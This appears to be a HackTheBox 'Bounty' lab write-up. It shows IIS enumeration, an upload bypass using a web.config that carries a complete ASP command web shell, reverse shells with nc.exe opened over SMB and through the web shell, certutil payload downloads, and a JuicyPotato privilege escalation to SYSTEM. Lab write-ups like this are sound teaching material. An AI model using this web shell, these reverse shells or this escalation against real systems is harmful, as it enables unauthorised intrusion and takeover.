---
title: "Bounty HackTheBox Writeup: IIS Upload Bypass and Juicy Potato"
description: >-
  Bounty HackTheBox writeup covering IIS enumeration, web.config upload bypass, web shell execution and Juicy Potato privilege escalation.
icon: windows
layout:
  title:
    visible: true
---

# Bounty

{% embed url="https://app.hackthebox.com/machines/Bounty" %}

{% hint style="warning" %}
**Skills:**

* IIS enumeration and directory fuzzing
* IIS `web.config` upload bypass and web shell execution
* Windows reverse shells over SMB
* `SeImpersonatePrivilege` escalation with Juicy Potato
{% endhint %}

## Reconnaissance

Create a workspace for the machine.

<figure><img src="../../../.gitbook/assets/image (1507).png" alt="" width="563"><figcaption></figcaption></figure>

The TTL of `128` indicates that the target is likely a Windows machine.

<figure><img src="../../../.gitbook/assets/image (1508).png" alt="" width="563"><figcaption></figcaption></figure>

### Port scan

{% code overflow="wrap" %}
```bash
sudo nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.6.49 -oG allPorts
```
{% endcode %}

Port `80` is open.

<figure><img src="../../../.gitbook/assets/image (1509).png" alt=""><figcaption></figcaption></figure>

Scan the web service in detail.

{% code overflow="wrap" %}
```bash
nmap -sCV -p80 10.129.6.49 -oN targeted
```
{% endcode %}

The scan identifies Microsoft IIS HTTPD 7.5.

<figure><img src="../../../.gitbook/assets/image (1510).png" alt=""><figcaption></figcaption></figure>

The page on port `80` only displays an image.

<figure><img src="../../../.gitbook/assets/image (1511).png" alt=""><figcaption></figcaption></figure>

### Directory enumeration

Fuzz the web server for files and directories.

{% code overflow="wrap" %}
```bash
gobuster dir -u http://10.129.6.49/ -w /usr/share/seclists/Discovery/Web-Content/common.txt -x asp,aspx -t 100 -r
```
{% endcode %}

The scan reveals:

* transfer.aspx
* `uploadedfiles`

<figure><img src="../../../.gitbook/assets/image (1512).png" alt=""><figcaption></figcaption></figure>

`transfer.aspx` accepts file uploads.

<figure><img src="../../../.gitbook/assets/image (1513).png" alt="" width="561"><figcaption></figcaption></figure>

An `.aspx` command shell is rejected because its extension is not allowed.

{% code overflow="wrap" %}
```bash
cp /usr/share/davtest/backdoors/aspx_cmd.aspx .
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1514).png" alt=""><figcaption></figcaption></figure>

Search for `All file extensions for a Windows IIS reverse shell`. HackTricks describes several relevant extensions, including `.asp`, `.aspx`, `.config`, and `.php`.

{% embed url="https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/iis-internet-information-services.html" %}

<figure><img src="../../../.gitbook/assets/image (1515).png" alt=""><figcaption></figcaption></figure>

The [Broken link](/broken/pages/Jw4POVVOzrF5yieQSNE7 "mention") allows execution through `.config` files.

#### Execute .config files

> If an application lets you upload a .config file into a served directory, an IIS web.config may be usable for code execution. One technique appends the payload inside an HTML comment: download an example here.
>
> More information and techniques to exploit this vulnerability here\[2]

Create a `web.config` file with the following content.

{% code overflow="wrap" %}
```bash
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
   <system.webServer>
      <handlers accessPolicy="Read, Script, Write">
         <add name="web_config" path="*.config" verb="*" modules="IsapiModule" scriptProcessor="%windir%\system32\inetsrv\asp.dll" resourceType="Unspecified" requireAccess="Write" preCondition="bitness64" />         
      </handlers>
      <security>
         <requestFiltering>
            <fileExtensions>
               <remove fileExtension=".config" />
            </fileExtensions>
            <hiddenSegments>
               <remove segment="web.config" />
            </hiddenSegments>
         </requestFiltering>
      </security>
   </system.webServer>
</configuration>
<!--
<% Response.write("-"&"->")%>
<%
Set oScript = Server.CreateObject("WSCRIPT.SHELL")
Set oScriptNet = Server.CreateObject("WSCRIPT.NETWORK")
Set oFileSys = Server.CreateObject("Scripting.FileSystemObject")

Function getCommandOutput(theCommand)
    Dim objShell, objCmdExec
    Set objShell = CreateObject("WScript.Shell")
    Set objCmdExec = objshell.exec(thecommand)

    getCommandOutput = objCmdExec.StdOut.ReadAll
end Function
%>

<BODY>
<FORM action="" method="GET">
<input type="text" name="cmd" size=45 value="<%= szCMD %>">
<input type="submit" value="Run">
</FORM>

<PRE>
<%= "\\" & oScriptNet.ComputerName & "\" & oScriptNet.UserName %>
<%Response.Write(Request.ServerVariables("server_name"))%>
<p>
<b>The server's port:</b>
<%Response.Write(Request.ServerVariables("server_port"))%>
</p>
<p>
<b>The server's software:</b>
<%Response.Write(Request.ServerVariables("server_software"))%>
</p>
<p>
<b>The server's software:</b>
<%Response.Write(Request.ServerVariables("LOCAL_ADDR"))%>
<% szCMD = request("cmd")
thisDir = getCommandOutput("cmd /c" & szCMD)
Response.Write(thisDir)%>
</p>
<br>
</BODY>



<%Response.write("<!-"&"-") %>
-->
```
{% endcode %}

The `.config` file uploads successfully.

<figure><img src="../../../.gitbook/assets/image (1516).png" alt=""><figcaption></figcaption></figure>

Browse to `/uploadedfiles/web.config` to access the web shell. The file is deleted after a few seconds.

<figure><img src="../../../.gitbook/assets/image (1517).png" alt=""><figcaption></figcaption></figure>

## Initial access

Use the web shell to obtain a reverse shell.

Place an executable Netcat in the current directory:

```bash
cp /usr/share/SecLists/Web-Shells/FuzzDB/nc.exe .
```

Start a SMB server to share the file:

```bash
smbserver.py smbFolder $(pwd) -smb2support
```

Set your machine as a listener on port 443:

```bash
sudo rlwrap nc -nvlp 443
```

<figure><img src="../../../.gitbook/assets/image (1518).png" alt=""><figcaption></figcaption></figure>

Execute the reverse shell command from the WebShell:

{% code overflow="wrap" %}
```bash
//10.10.15.2/smbFolder/nc.exe -e cmd 10.10.15.2 443

http://10.129.6.49/uploadedfiles/web.config?cmd=%2F%2F10.10.15.2%2FsmbFolder%2Fnc.exe+-e+cmd+10.10.15.2+443
```
{% endcode %}

The reverse shell connects successfully.

<figure><img src="../../../.gitbook/assets/image (1519).png" alt=""><figcaption></figcaption></figure>

Retrieve the user flag.

<figure><img src="../../../.gitbook/assets/image (1520).png" alt=""><figcaption></figcaption></figure>

## Privilege escalation

The current user has the `SeImpersonatePrivilege` privilege.

{% code overflow="wrap" %}
```bash
whoami /priv
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1522).png" alt=""><figcaption></figcaption></figure>

Download `JP.exe`.

{% embed url="https://github.com/k4sth4/Juicy-Potato/tree/main/x64" %}

Transfer it, together with Netcat, to the target machine.

{% code overflow="wrap" %}
```bash
certutil.exe -f -urlcache -split http://10.10.15.2:8000/JP.exe
certutil.exe -f -urlcache -split http://10.10.15.2:8000/nc.exe
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1523).png" alt=""><figcaption></figcaption></figure>

Start a listener on port `1234`.

{% code overflow="wrap" %}
```bash
sudo rlwrap nc -nvlp 1234
```
{% endcode %}

Run Juicy Potato to execute `cmd.exe` as `SYSTEM`.

{% code overflow="wrap" %}
```bash
.\JP.exe -t * -l 1337 -p C:/Windows/System32/cmd.exe -a "/c c:/Users/merlin/Downloads/nc.exe -e cmd 10.10.15.2 1234"
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1521).png" alt=""><figcaption></figcaption></figure>

Retrieve the root flag.

<figure><img src="../../../.gitbook/assets/image (1524).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1525).png" alt="" width="515"><figcaption></figcaption></figure>
